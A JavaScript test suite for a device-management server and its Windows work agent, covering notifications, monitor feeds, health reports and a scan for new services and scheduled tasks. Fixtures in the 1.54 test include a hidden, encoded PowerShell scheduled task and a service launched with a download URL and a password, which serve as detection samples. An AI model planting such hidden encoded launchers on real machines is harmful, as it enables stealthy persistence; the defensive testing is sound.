test('1.50.1 a work agent before 1.4.1, told again about its update and not downloading it (1.5 s here): its event stream ended once, so a request stuck behind it goes through; one that starts downloading, or a 1.4.1, keeps its stream', async () => {
  const s = await startServer('unstick1501', 8792);
  const streams = {};
  try {
    const own = app(s.key, 'ownpc001501', 'Owner Laptop', 'windows', from('100.64.51.4'));
    assert.equal((await s.req('GET', '/api/me', { headers: own })).status, 200);
    fs.mkdirSync(s.dist, { recursive: true });
    fs.writeFileSync(path.join(s.dist, 'BeamWork.exe'), 'MZ agent');
    fs.writeFileSync(path.join(s.dist, 'BeamWork.exe.json'), JSON.stringify({ version: '1.4.2', sha256: '0'.repeat(64), size: 8, sig: 'x' }));
    const r = await post(s, '/api/work/enroll', { max: 3, anyMachine: true }, own);
    assert.equal(r.status, 201, r.body);
    const enroll = async (id, name, version, ip) => {
      const h = { ...from(ip), 'X-Beam-Device-Id': id, 'X-Beam-Device': encodeURIComponent(name), 'X-Beam-Platform': 'work', 'X-Beam-App-Version': version };
      const got = await s.req('POST', '/api/login', { headers: json(h), body: JSON.stringify({ secret: r.json.key, client: 'app', deviceId: id }) });
      assert.equal(got.status, 200, got.body);
      return { ...h, Authorization: `Bearer ${got.json.key}` };
    };
    const pcs = {
      stuck: await enroll('camsrv01501', 'Camera Server', '1.3.3', '100.64.51.10'),
      busy: await enroll('acclap01501', 'Access Laptop', '1.4.0', '100.64.51.11'),
      fixed: await enroll('desk0001501', 'Front Desk', '1.4.1', '100.64.51.12'),
    };
    for (const [k, h] of Object.entries(pcs)) {
      streams[k] = await openEvents(s.port, h);
      await streams[k].wait('hello');
    }
    for (const h of Object.values(pcs)) {
      const put = await s.req('PUT', '/api/devices/me/status', { headers: json(h), body: JSON.stringify({ hostname: 'pc' }) });
      assert.ok(put.status < 300, put.body);
    }
    for (const k of Object.keys(pcs)) await streams[k].wait('app-update', d => d?.work?.version === '1.4.2');
    const dl = await s.req('GET', '/download/work', { headers: pcs.busy });
    assert.equal(dl.status, 200, 'the one that downloads in time');
    await waitFor(() => streams.stuck.closed, 6000);
    await waitFor(() => /Camera Server didn’t start downloading its update: its event stream ended/.test(s.out), 3000);
    await sleep(1500);
    assert.ok(!streams.busy.closed, 'downloading: its stream stays');
    assert.ok(!streams.fixed.closed, 'the agent 1.4.1: never ended');
    assert.doesNotMatch(s.out, /(Access Laptop|Front Desk) didn’t start downloading/);
  } finally {
    for (const st of Object.values(streams)) st.close();
    await s.stop();
  }
});

test('1.48 the hub and quiet PCs: status hostname; a device’s notifications (all, alerts, none) set from any trusted device, its app told at once; a monitor feed key reads GET /api/monitor only (every device: status, MACs, hostname, Tailscale, history, sessions); ntfy sequence ids replace an alert, clear and delete it; http actions kept out of sight, pressed on a trusted device, sent only to the machine the app posts from; an enrollment key asks Tailscale again before refusing', async () => {
  const IP = { laptop: '100.64.94.20', shop: '100.64.94.21', hub: '100.64.94.30', acc: '100.64.94.40' };
  const ts = await fakeTailscale({
    self: ['100.64.94.100'],
    peers: [
      { name: 'robin-laptop', ips: [IP.laptop], user: 'robin@example.com' },
      { name: 'shop-desktop', ips: [IP.shop], user: 'robin@example.com' },
      { name: 'hub-server', ips: [IP.hub], user: 'robin@example.com' },
      { name: 'accesscontrol-laptop', ips: [IP.acc], user: 'robin@example.com' },
    ],
  });
  const s = await startServer('occ-hub', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket, BEAM_TAILSCALE_OWNERS: 'robin@example.com' } });
  const hits = [];
  const hub = http.createServer((q, res) => {
    let b = '';
    q.on('data', c => { b += c; });
    q.on('end', () => { hits.push({ method: q.method, url: q.url, token: q.headers['x-hub-token'], body: b }); res.writeHead(q.url === '/fail' ? 500 : 200); res.end('ok'); });
  });
  await new Promise(r => hub.listen(0, '127.0.0.1', r));
  const hp = hub.address().port;
  try {
    const K = s.key;
    const own = app(K, 'ownlaptop01', 'Robin Laptop', 'windows', from(IP.laptop));
    const shop = app(K, 'shopdesk001', 'Shop Desktop', 'windows', from(IP.shop));
    for (const h of [own, shop]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const list = async () => (await s.req('GET', '/api/devices', { headers: own })).json.devices;
    let r = await s.req('GET', '/api/info', { headers: own });
    for (const f of ['device-notifications', 'monitor-feed', 'inbox-sequence']) assert.ok(r.json.features.includes(f), f);
    // 1. hostname in a status report (a building monitor matches PCs by it).
    r = await s.req('PUT', '/api/devices/me/status', { headers: json(shop), body: JSON.stringify({ hostname: 'SHOP-DESKTOP', os: 'Windows 11 Pro', macs: ['AA-BB-CC-DD-EE-01'] }) });
    assert.equal(r.status, 204, r.body);
    assert.equal((await list()).find(d => d.id === 'shopdesk001').status.hostname, 'SHOP-DESKTOP');
    r = await s.req('PUT', '/api/devices/me/status', { headers: json(shop), body: JSON.stringify({ hostname: 'not a name!' }) });
    assert.equal(r.status, 400);
    // 2. Its notifications, from another device; its own app hears at once.
    const shopEv = await openEvents(s.port, shop);
    await shopEv.wait('hello');
    const settingsOf = async () => (await list()).find(d => d.id === 'shopdesk001').settings;
    assert.equal((await settingsOf()).notifications, undefined, 'all: not said');
    r = await s.req('PUT', '/api/devices/shopdesk001/settings', { headers: json(own), body: JSON.stringify({ notifications: 'none' }) });
    assert.equal(r.status, 204, r.body);
    assert.equal((await settingsOf()).notifications, 'none');
    await waitFor(() => shopEv.events.some(e => e.event === 'devices' && e.data.devices.find(d => d.id === 'shopdesk001')?.settings.notifications === 'none'), 5000);
    r = await s.req('PUT', '/api/devices/me/settings', { headers: json(shop), body: JSON.stringify({ notifications: 'alerts' }) });
    assert.equal(r.status, 204, 'the PC itself');
    assert.equal((await settingsOf()).notifications, 'alerts');
    assert.equal((await s.req('PUT', '/api/devices/shopdesk001/settings', { headers: json(own), body: JSON.stringify({ notifications: 'some' }) })).status, 400);
    r = await s.req('PUT', '/api/devices/shopdesk001/settings', { headers: json(own), body: JSON.stringify({ notifications: 'all' }) });
    assert.equal(r.status, 204);
    assert.equal((await settingsOf()).notifications, undefined);
    assert.match(s.out, /Shop Desktop shows no notifications now \(set on Robin Laptop\)/);
    shopEv.close();
    // 3. A monitor feed: its key reads GET /api/monitor, nothing else; shown once; removed, it stops.
    r = await post(s, '/api/work/feeds', { name: 'Site Hub' }, own);
    assert.equal(r.status, 201, r.body);
    const feedKey = r.json.key;
    assert.match(feedKey, /^bm_[A-Za-z0-9_-]{32}$/);
    const mon = k => s.req('GET', '/api/monitor', { headers: { ...from(IP.hub), ...(k && { Authorization: `Bearer ${k}` }) } });
    r = await mon(feedKey);
    assert.equal(r.status, 200, r.body);
    assert.equal(r.headers['cache-control'], 'no-store');
    const pc = r.json.devices.find(d => d.id === 'shopdesk001');
    assert.equal(pc.hostname, 'SHOP-DESKTOP');
    assert.deepEqual(pc.macs, ['aa:bb:cc:dd:ee:01']);
    assert.equal(pc.status.os, 'Windows 11 Pro');
    assert.deepEqual([pc.tailscale.name, pc.tailscale.ip, pc.work, pc.platform], ['shop-desktop', IP.shop, false, 'windows']);
    assert.ok(Array.isArray(pc.history) && Array.isArray(pc.rc) && Array.isArray(r.json.sessions));
    assert.ok(r.json.at > 0 && r.json.version);
    assert.equal((await mon(`bm_${'x'.repeat(32)}`)).status, 401);
    assert.equal((await mon(null)).status, 401);
    assert.equal((await s.req('GET', '/api/me', { headers: { ...from(IP.hub), Authorization: `Bearer ${feedKey}` } })).status, 401, 'no sign-in anywhere else');
    assert.equal((await s.req('POST', '/api/monitor', { headers: { Authorization: `Bearer ${feedKey}` } })).status, 405);
    let work = (await s.req('GET', '/api/work', { headers: own })).json;
    assert.deepEqual(work.feeds.map(f => [f.name, f.by, f.lastFrom]), [['Site Hub', 'Robin Laptop', 'hub-server']]);
    assert.ok(work.feeds[0].lastUsed > 0);
    assert.ok(!JSON.stringify(work).includes(feedKey.slice(3, 15)), 'never the key itself');
    assert.equal((await s.req('DELETE', `/api/work/feeds/${work.feeds[0].id}`, { headers: own })).status, 204);
    assert.equal((await mon(feedKey)).status, 401, 'removed');
    assert.ok(!s.out.includes(feedKey));
    // 4. The inbox's sequence ids: the same app's alert with the same one is replaced; clear; delete.
    r = await post(s, '/api/inbox/senders', { name: 'Site Hub' }, own);
    assert.equal(r.status, 201, r.body);
    const nk = r.json.key;
    const ntfy = (method, route, headers = {}, body) => s.req(method, route, { headers: { ...from(IP.hub), ...headers }, ...(body !== undefined && { body }) });
    const alerts = async () => (await s.req('GET', '/api/inbox', { headers: own })).json.alerts;
    const ownEv = await openEvents(s.port, own);
    await ownEv.wait('hello');
    r = await ntfy('POST', `/notify/${nk}`, { 'X-Title': 'Camera 4 offline', 'X-Sequence-ID': 'occhub-17' }, 'down since 10:02');
    assert.equal(r.status, 200, r.body);
    assert.equal(r.json.sequence_id, 'occhub-17');
    const first = r.json.id;
    r = await ntfy('POST', `/notify/${nk}`, { 'X-Title': 'Camera 4 offline', SID: 'occhub-17' }, 'down since 10:02 (still)');
    assert.equal(r.status, 200, r.body);
    let a = (await alerts()).filter(x => x.seq === 'occhub-17');
    assert.deepEqual(a.map(x => x.text), ['down since 10:02 (still)'], 'replaced');
    await waitFor(() => ownEv.events.some(e => e.event === 'inbox' && e.data.replaces?.includes(first)), 5000);
    r = await ntfy('POST', '/notify', { 'Content-Type': 'application/json' }, JSON.stringify({ topic: nk, message: 'disk 91%', sequence_id: 'occhub-18' }));
    assert.equal(r.status, 200, r.body);
    r = await ntfy('PUT', `/notify/${nk}/occhub-18`, {}, 'disk 93%');
    assert.equal(r.status, 200, r.body);
    assert.deepEqual((await alerts()).filter(x => x.seq === 'occhub-18').map(x => x.text), ['disk 93%'], 'the path form');
    r = await ntfy('PUT', `/notify/${nk}/occhub-17/clear`);
    assert.deepEqual([r.status, r.json.event, r.json.sequence_id], [200, 'message_clear', 'occhub-17']);
    assert.ok((await alerts()).find(x => x.seq === 'occhub-17').cleared > 0);
    r = await ntfy('DELETE', `/notify/${nk}/occhub-18`);
    assert.deepEqual([r.status, r.json.event], [200, 'message_delete']);
    assert.equal((await alerts()).filter(x => x.seq === 'occhub-18').length, 0);
    assert.equal((await ntfy('PUT', `/notify/bn_${'x'.repeat(32)}/occhub-17/clear`)).status, 403);
    assert.equal((await ntfy('POST', `/notify/${nk}`, { 'X-Sequence-ID': 'not one!' }, 'x')).status, 400);
    assert.equal((await ntfy('PATCH', `/notify/${nk}/occhub-17/clear`)).status, 405);
    ownEv.close();
    // 5. http actions: devices see a label; a trusted device presses one; Beam's server sends it to the machine the app
    // posts from (here this PC: posted from here), the alert cleared when it said to.
    const acts = [
      { action: 'http', label: 'Acknowledge', url: `http://127.0.0.1:${hp}/ack?sig=s3cr3tsig`, headers: { 'X-Hub-Token': 'tok3n1' }, body: '{"by":"beam"}', clear: true },
      { action: 'http', label: 'Snooze 1h', url: `http://127.0.0.1:${hp}/fail`, method: 'PUT' },
      { action: 'view', label: 'Open', url: 'https://example.com/x' },
    ];
    r = await s.req('POST', '/notify', { headers: json(), body: JSON.stringify({ topic: nk, title: 'UPS on battery', message: 'x', actions: acts, sequence_id: 'occhub-19' }) });
    assert.equal(r.status, 200, r.body);
    a = (await alerts()).find(x => x.seq === 'occhub-19');
    assert.deepEqual(a.actions, [{ label: 'Acknowledge', http: true, clear: true }, { label: 'Snooze 1h', http: true }, { label: 'Open', url: 'https://example.com/x' }]);
    assert.ok(!JSON.stringify(a).includes('s3cr3tsig') && !JSON.stringify(a).includes('tok3n1'), 'never the request itself');
    r = await post(s, `/api/inbox/alerts/${a.id}/actions/0`, {}, own);
    assert.equal(r.status, 200, r.body);
    assert.deepEqual([r.json.ok, r.json.status, r.json.cleared], [true, 200, true]);
    assert.deepEqual(hits[0], { method: 'POST', url: '/ack?sig=s3cr3tsig', token: 'tok3n1', body: '{"by":"beam"}' });
    assert.ok((await alerts()).find(x => x.seq === 'occhub-19').cleared > 0);
    r = await post(s, `/api/inbox/alerts/${a.id}/actions/1`, {}, own);
    assert.equal(r.status, 502, r.body);
    assert.equal(hits[1].method, 'PUT');
    assert.equal((await post(s, `/api/inbox/alerts/${a.id}/actions/2`, {}, own)).status, 404, 'a view action is opened, not sent');
    // The header form.
    r = await s.req('POST', `/notify/${nk}`, { headers: { 'X-Actions': `http, Snooze 1d, http://127.0.0.1:${hp}/snooze, method=POST, headers.X-Hub-Token=tok3n2, body=1d, clear=true` }, body: 'z' });
    assert.equal(r.status, 200, r.body);
    a = (await alerts())[0];
    assert.deepEqual(a.actions, [{ label: 'Snooze 1d', http: true, clear: true }]);
    r = await post(s, `/api/inbox/alerts/${a.id}/actions/0`, {}, own);
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(hits[2], { method: 'POST', url: '/snooze', token: 'tok3n2', body: '1d' });
    // Posted from the hub's machine, a button to anywhere else isn't sent.
    r = await ntfy('POST', '/notify', { 'Content-Type': 'application/json' }, JSON.stringify({ topic: nk, message: 'y', actions: [{ action: 'http', label: 'Go', url: `http://127.0.0.1:${hp}/x` }] }));
    assert.equal(r.status, 200, r.body);
    a = (await alerts())[0];
    assert.equal(a.from, 'hub-server');
    r = await post(s, `/api/inbox/alerts/${a.id}/actions/0`, {}, own);
    assert.deepEqual([r.status, r.json.reason], [409, 'host']);
    assert.equal(hits.length, 3);
    assert.ok(!s.out.includes('s3cr3tsig') && !s.out.includes('tok3n1') && !s.out.includes('tok3n2'), 'never in the log');
    // 6. An enrollment key from a machine tagged a moment ago (Beam's copy of the tailnet older): Tailscale asked again.
    r = await post(s, '/api/work/enroll', { max: 2 }, own);
    assert.equal(r.status, 201, r.body);
    const ek = r.json.key;
    ts.peers.find(p => p.name === 'accesscontrol-laptop').info.Tags = ['tag:work'];
    const calls = ts.statusCalls;
    r = await s.req('POST', '/api/login', { headers: json({ ...from(IP.acc), 'X-Beam-Device-Id': 'acclaptop01', 'X-Beam-Platform': 'windows' }), body: JSON.stringify({ secret: ek, client: 'app' }) });
    assert.equal(r.status, 200, r.body);
    assert.ok(ts.statusCalls > calls, 'Tailscale asked again');
    assert.equal((await s.req('GET', '/api/me', { headers: app(r.json.key, 'acclaptop01', 'Access Control', 'windows', from(IP.acc)) })).status, 200);
    assert.equal((await list()).find(d => d.id === 'acclaptop01').work, true);
    r = await s.req('POST', '/api/login', { headers: json({ ...from(IP.laptop), 'X-Beam-Device-Id': 'notwork0002', 'X-Beam-Platform': 'windows' }), body: JSON.stringify({ secret: ek, client: 'app' }) });
    assert.equal(r.status, 403, 'still not from an untagged machine');
  } finally {
    hub.close();
    await s.stop();
    await ts.close();
  }
});

test('1.49 a work PC’s health (the work agent 1.3): status `health` checked and cut (unknown fields dropped), a new bad finding alerts once (“Health” in the inbox; the log says how many), warnings don’t; in Device info’s list and the monitor feed', async () => {
  const s = await startServer('health149', 8791);
  try {
    const K = s.key;
    const pc = app(K, 'frontdesk0149', 'Front Desk', 'windows', { 'X-Beam-App-Version': '1.38.0', ...from('100.64.49.2') });
    const own = app(K, 'ownpc000149', 'Owner Laptop', 'windows', from('100.64.49.4'));
    for (const h of [pc, own]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: own })).json.features.includes('work-health'));
    const put = health => s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify({ health }) });
    const alerts = async () => (await s.req('GET', '/api/alerts', { headers: own })).json.alerts.filter(a => a.kind === 'health');
    const disk = { id: 'disk-failing:WDC WD10', level: 'bad', title: 'A disk is about to fail', summary: 'WDC WD10: its SMART check predicts a failure.' };
    const low = { id: 'drive-low:D:', level: 'warn', title: 'A drive is getting full', summary: 'D: has 9 GB free of 100 GB.' };
    const health = {
      at: Date.now(), cpu: { load: 12.6 }, memory: { used: 6e9, total: 8e9 },
      drives: [{ name: 'C:', label: 'System', free: 120e9, total: 256e9 }, { name: 'D:', free: 9e9, total: 100e9 }, { name: 'E:', free: 5, total: 1 }],
      disks: [{ model: 'WDC WD10 ' + 'x'.repeat(100), media: 'HDD', size: 1e12, health: 'warning', failing: true, temp: 41, wear: 3, hours: 40000, readErrors: 2, made: 'up',
        number: 3, letters: ['G:', 'bad', 'H:'], resets: 700, badBlocks: 0 }],
      battery: { health: 64, cycles: 300 }, antivirus: [{ name: 'ESET Endpoint Security', on: true, current: true }], restartPending: true,
      events: { days: 7, hardware: 0, disk: 3, badBlocks: 1, diskResets: 2, corruption: 0, unexpected: 1, serviceCrashes: 0 },
      checks: [disk, low], future: { anything: 1 },
    };
    // 1. Checked and kept: cut, the unknown left out; a bad finding alerts once with its words, "Health" in the inbox.
    assert.equal((await put(health)).status, 204);
    const d = (await s.req('GET', '/api/devices', { headers: own })).json.devices.find(x => x.id === pc['X-Beam-Device-Id']);
    const h = d.status.health;
    assert.deepEqual([h.cpu, h.memory.used, h.drives.map(x => x.name), h.disks[0].model.length, h.disks[0].failing, h.disks[0].made, h.future],
      [{ load: 13 }, 6e9, ['C:', 'D:'], 80, true, undefined, undefined]);
    assert.deepEqual([h.battery, h.restartPending, h.events.badBlocks, h.checks.length], [{ health: 64, cycles: 300 }, true, 1, 2]);
    assert.deepEqual([h.disks[0].number, h.disks[0].letters, h.disks[0].resets, h.disks[0].badBlocks], [3, ['G:', 'H:'], 700, undefined], '(1.49.2) which disk');
    let list = await alerts();
    assert.equal(list.length, 1, 'one alert');
    assert.equal(list[0].text, 'Front Desk: A disk is about to fail (WDC WD10: its SMART check predicts a failure.)');
    const inbox = (await s.req('GET', '/api/inbox', { headers: own })).json.alerts[0];
    assert.deepEqual([inbox.sender, inbox.title], ['beam', 'Health']);
    // (1.49.1, the user: "it should be logged") its words in the log: the alert, and the list when it changes
    await waitFor(() => /Alert: Front Desk: A disk is about to fail \(WDC WD10: its SMART check predicts a failure\.\)/.test(s.out), 5000);
    await waitFor(() => /Front Desk's health: bad: A disk is about to fail \(WDC WD10: its SMART check predicts a failure\.\); warn: A drive is getting full/.test(s.out), 5000);
    // 2. The same again, a warning more: nothing new. (1.49.3) The same findings with other numbers: not logged again.
    assert.equal((await put({ ...health, checks: [disk, low, { id: 'disk-hot:x', level: 'warn', title: 'A disk is hot' }] })).status, 204);
    assert.equal((await alerts()).length, 1, 'still one');
    await waitFor(() => /warn: A disk is hot/.test(s.out), 5000);
    const lines = () => (s.out.match(/Front Desk's health: /g) || []).length;
    const logged = lines();
    assert.equal((await put({ ...health, checks: [disk, { ...low, summary: 'D: has 8 GB free of 100 GB.' }, { id: 'disk-hot:x', level: 'warn', title: 'A disk is hot' }] })).status, 204);
    await sleep(300);
    assert.equal(lines(), logged, 'only its numbers changed: not logged again');
    // 3. Refused: checks that aren't a list, a level that isn't one.
    assert.equal((await put({ ...health, checks: 'bad' })).status, 400);
    assert.equal((await put({ ...health, checks: [{ level: 'awful', title: 'x' }] })).status, 400);
    assert.equal((await put('nope')).status, 400);
    // 4. In the monitor feed, whole.
    const key = (await post(s, '/api/work/feeds', { name: 'Site Hub' }, own)).json.key;
    const feed = (await s.req('GET', '/api/monitor', { headers: { Authorization: `Bearer ${key}` } })).json;
    const f = feed.devices.find(x => x.id === pc['X-Beam-Device-Id']);
    assert.deepEqual([f.status.health.checks.map(c => c.id), f.status.health.disks[0].temp], [['disk-failing:WDC WD10', 'drive-low:D:', 'disk-hot:x'], 41]);
  } finally { await s.stop(); }
});

test('1.54 the building hub’s checks on a work PC (the work agent 1.6): remote-access tools, new services and scheduled tasks (a program’s path and flags, never its arguments), Windows Update, BitLocker; checked and cut, no alert of Beam’s own, whole in the monitor feed; the agent’s own look keeps a baseline and flags what’s new', async () => {
  const s = await startServer('hub154', 8793);
  try {
    const K = s.key;
    const pc = app(K, 'workdesk0154', 'Work Desk', 'work', { 'X-Beam-App-Version': '1.6.0', ...from('100.64.54.2') });
    const own = app(K, 'ownpc000154', 'Owner Laptop', 'windows', from('100.64.54.4'));
    for (const h of [pc, own]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const put = health => s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify({ health }) });
    const t = Date.now();
    const svc = { name: 'Updater', display: 'Updater service', start: 'auto', run: 'C:\\Users\\Public\\u.exe', flags: ['encoded', 'download', 'nonsense', 'encoded'], account: 'LocalSystem', at: t - 5000, args: '-enc SECRET' };
    const health = {
      at: t, checks: [],
      remoteTools: [{ name: 'AnyDesk', version: '9.0.1', running: true }, { name: 'Chrome Remote Desktop', running: 'yes' }, { version: '1' }, 'TeamViewer'],
      services: { total: 312, added: [svc, { name: '', run: 'x', at: t }, { name: 'Old', run: 'C:\\x.exe', at: 5 }], more: 3 },
      tasks: { total: 180, added: [{ name: '\\Updater ' + 'x'.repeat(300), start: 'logon', run: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', flags: ['hidden', 'script'], account: 'NT AUTHORITY\\SYSTEM', at: t - 1000 }] },
      updates: { pending: 2, pendingSince: t - 4 * 864e5, lastInstalled: t - 20 * 864e5, rebootRequired: true, checkedAt: t, searchedAt: t - 3600e3 },
      bitlocker: [{ drive: 'C:', protection: 'on', encrypted: 100 }, { drive: 'D:', protection: 'weird', encrypted: 250 }, { drive: 'nope', protection: 'on' }],
    };
    // 1. Kept as checked: unknown fields and flags dropped, text cut, a bad entry left out; no alert of Beam's own.
    assert.equal((await put(health)).status, 204);
    const d = (await s.req('GET', '/api/devices', { headers: own })).json.devices.find(x => x.id === pc['X-Beam-Device-Id']);
    const h = d.status.health;
    assert.deepEqual(h.remoteTools, [{ name: 'AnyDesk', version: '9.0.1', running: true }, { name: 'Chrome Remote Desktop', running: false }]);
    assert.deepEqual(h.services, { total: 312, added: [{ name: 'Updater', display: 'Updater service', start: 'auto', run: 'C:\\Users\\Public\\u.exe', flags: ['encoded', 'download'], account: 'LocalSystem', at: t - 5000 }], more: 3 });
    assert.deepEqual([h.tasks.total, h.tasks.added[0].name.length, h.tasks.added[0].flags, h.tasks.added[0].start], [180, 256, ['hidden', 'script'], 'logon']);
    assert.deepEqual(h.updates, { pending: 2, pendingSince: t - 4 * 864e5, lastInstalled: t - 20 * 864e5, rebootRequired: true, checkedAt: t, searchedAt: t - 3600e3 });
    assert.deepEqual(h.bitlocker, [{ drive: 'C:', protection: 'on', encrypted: 100 }, { drive: 'D:', protection: 'unknown', encrypted: 0 }]);
    assert.doesNotMatch(JSON.stringify(d), /SECRET/, 'never an argument');
    assert.equal((await s.req('GET', '/api/alerts', { headers: own })).json.alerts.filter(a => a.kind === 'health').length, 0, 'the hub judges them');
    // 2. Nothing waiting: no pendingSince; a part that isn't right is left out, the rest kept.
    assert.equal((await put({ ...health, updates: { pending: 0, pendingSince: t, rebootRequired: false, checkedAt: t }, services: { added: [] }, tasks: 'x' })).status, 204);
    const h2 = (await s.req('GET', '/api/devices', { headers: own })).json.devices.find(x => x.id === pc['X-Beam-Device-Id']).status.health;
    assert.deepEqual([h2.updates, h2.services, h2.tasks, h2.remoteTools.length], [{ pending: 0, rebootRequired: false, checkedAt: t }, undefined, undefined, 2]);
    // 3. In the monitor feed, whole.
    assert.equal((await put(health)).status, 204);
    const key = (await post(s, '/api/work/feeds', { name: 'Site Hub' }, own)).json.key;
    const feed = (await s.req('GET', '/api/monitor', { headers: { Authorization: `Bearer ${key}` } })).json;
    const f = feed.devices.find(x => x.id === pc['X-Beam-Device-Id']).status.health;
    assert.deepEqual([f.remoteTools[0].name, f.services.added[0].flags, f.updates.pendingSince, f.bitlocker[0].protection, feed.version], ['AnyDesk', ['encoded', 'download'], t - 4 * 864e5, 'on', JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8')).version]);
    // 4. (1.54.1, Windows 1.42: a PC's own app reports health too) where HW Blackbox runs, its findings alert already:
    // a new bad health finding there goes to its page and the log, not a second alert.
    const desk = app(K, 'homedesk0154', 'Home Desk', 'windows', { 'X-Beam-App-Version': '1.42.0', ...from('100.64.54.6') });
    assert.equal((await s.req('GET', '/api/me', { headers: desk })).status, 200);
    const putDesk = body => s.req('PUT', '/api/devices/me/status', { headers: json(desk), body: JSON.stringify(body) });
    const hwb = { version: '1.5.0', counts: { bad: 0, warn: 0, info: 0, ok: 5 }, checks: [], at: t };
    assert.equal((await putDesk({ hwBlackbox: hwb, health: { at: t, checks: [] } })).status, 204);
    assert.equal((await putDesk({ hwBlackbox: hwb, health: { at: t, checks: [{ id: 'drive-low:C:', level: 'bad', title: 'The system drive is nearly full' }] } })).status, 204);
    await waitFor(() => /Health \(HW Blackbox there alerts\): Home Desk: The system drive is nearly full/.test(s.out), 5000);
    assert.equal((await s.req('GET', '/api/alerts', { headers: own })).json.alerts.filter(a => a.kind === 'health').length, 0, 'no second alert');
  } finally { await s.stop(); }

  // 4. The agent's own look (BeamWork.exe security, test mode): the first is the baseline; a service and a task added
  // after it are listed with their program's path (svchost: its DLL), flags from their arguments and the account,
  // never the arguments themselves; the one that looks wrong first.
  const exe = path.join(ROOT, 'work-agent', 'bin', 'BeamWork.exe');
  if (!IS_WIN || !fs.existsSync(exe)) return console.log('    (the agent part skipped: BeamWork.exe isn’t built: work-agent\\build.cmd)');
  const data = path.join(TMP, 'work-security-data'), tasksDir = path.join(TMP, 'work-security-tasks'), extra = path.join(TMP, 'work-security-services.json');
  fs.mkdirSync(path.join(tasksDir, 'Vendor'), { recursive: true });
  const task = (cmd, args, user) => `\uFEFF<?xml version="1.0" encoding="UTF-16"?>\r\n<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers><Principals><Principal id="Author"><UserId>${user}</UserId></Principal></Principals><Settings><Enabled>true</Enabled></Settings><Actions Context="Author"><Exec><Command>${cmd}</Command>${args ? `<Arguments>${args}</Arguments>` : ''}</Exec></Actions></Task>`;
  const writeTask = (name, xml) => fs.writeFileSync(path.join(tasksDir, name), Buffer.from(xml, 'utf16le'));
  writeTask('Vendor\\Old Task', task('"C:\\Program Files\\Vendor\\old.exe"', '', 'S-1-5-18'));
  fs.writeFileSync(extra, JSON.stringify([{ name: 'BeamTestOld', image: '"C:\\Program Files\\Vendor\\svc.exe" --run', account: 'LocalSystem', start: 2 }]));
  const env = { ...process.env, BEAMWORK_DATA: data, BEAMWORK_TEST: '1', BEAMWORK_TEST_TASKS: tasksDir, BEAMWORK_TEST_SERVICES: extra };
  const look = () => {
    const r = spawnSync(exe, ['security'], { env, encoding: 'utf8', timeout: 120000 });
    assert.equal(r.status, 0, r.stdout + r.stderr);
    return JSON.parse(r.stdout.trim().split(/\r?\n/).pop());
  };
  let x = look();
  assert.deepEqual([x.services.added, x.tasks.added, x.tasks.total], [[], [], 1], 'the first look is the baseline');
  assert.ok(x.services.total > 1 && Array.isArray(x.remoteTools) && x.updates && Number.isInteger(x.updates.pending), JSON.stringify(x).slice(0, 400));
  writeTask('Vendor\\Fine Task', task('%ProgramFiles%\\Vendor\\fine.exe', '/quiet', 'S-1-5-18'));
  writeTask('Sneaky', task('powershell.exe', '-NoP -w hidden -enc QQBCAEMA', 'S-1-5-18'));
  fs.writeFileSync(extra, JSON.stringify([
    { name: 'BeamTestOld', image: '"C:\\Program Files\\Vendor\\svc.exe" --run', account: 'LocalSystem', start: 2 },
    { name: 'BeamTestNew', display: 'Beam test new', image: 'C:\\Users\\Public\\agent.exe --url https://example.invalid/x --password hunter2', account: '.\\svcuser', start: 3 },
    { name: 'BeamTestShared', image: '%SystemRoot%\\System32\\svchost.exe -k netsvcs', dll: '%SystemRoot%\\System32\\beamtest.dll', account: 'LocalSystem', start: 2 },
  ]));
  x = look();
  const out = JSON.stringify(x);
  assert.doesNotMatch(out, /hunter2|QQBCAEMA|--url|\/quiet|-NoP/, 'never an argument');
  assert.deepEqual(x.services.added.map(a => [a.name, a.run, a.flags, a.account, a.start]), [
    ['BeamTestNew', 'C:\\Users\\Public\\agent.exe', ['download'], '.\\svcuser', 'manual'],
    ['BeamTestShared', path.join(process.env.SystemRoot, 'System32', 'beamtest.dll'), undefined, 'LocalSystem', 'auto'],
  ]);
  const tasks = Object.fromEntries(x.tasks.added.map(a => [a.name, a]));
  assert.deepEqual(Object.keys(tasks), ['\\Sneaky', '\\Vendor\\Fine Task'], 'the one that looks wrong first');
  assert.deepEqual([tasks['\\Sneaky'].run.toLowerCase(), tasks['\\Sneaky'].flags, tasks['\\Sneaky'].start, tasks['\\Sneaky'].account],
    [path.join(process.env.SystemRoot, 'System32', 'WindowsPowerShell', 'v1.0', 'powershell.exe').toLowerCase(), ['encoded', 'hidden'], 'logon', 'NT AUTHORITY\\SYSTEM'], 'a bare name found as Windows finds it');
  assert.equal(tasks['\\Vendor\\Fine Task'].run, path.join(process.env.ProgramFiles, 'Vendor', 'fine.exe'));
  assert.equal(tasks['\\Vendor\\Fine Task'].flags, undefined);
  assert.ok(x.services.added.every(a => a.at > Date.now() - 600e3) && x.tasks.total === 3);
  // 5. A third look: the same ones, the same times (kept on disk).
  const y = look();
  assert.deepEqual(y.services.added.map(a => a.at), x.services.added.map(a => a.at));
});

test('1.55 the building hub’s second list (the work agent 1.7, Windows 1.43): sign-ins, network, autostart, accounts, programs and firewall/SMBv1/hosts/root certificates checked and cut; the programs list kept while only its hash comes; all of it in the monitor feed', async () => {
  const s = await startServer('hub155', 8793);
  try {
    const K = s.key;
    const pc = app(K, 'workdesk0155', 'Work Desk', 'work', { 'X-Beam-App-Version': '1.7.0', ...from('100.64.55.2') });
    const own = app(K, 'ownpc000155', 'Owner Laptop', 'windows', from('100.64.55.4'));
    for (const h of [pc, own]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const put = health => s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify({ health }) });
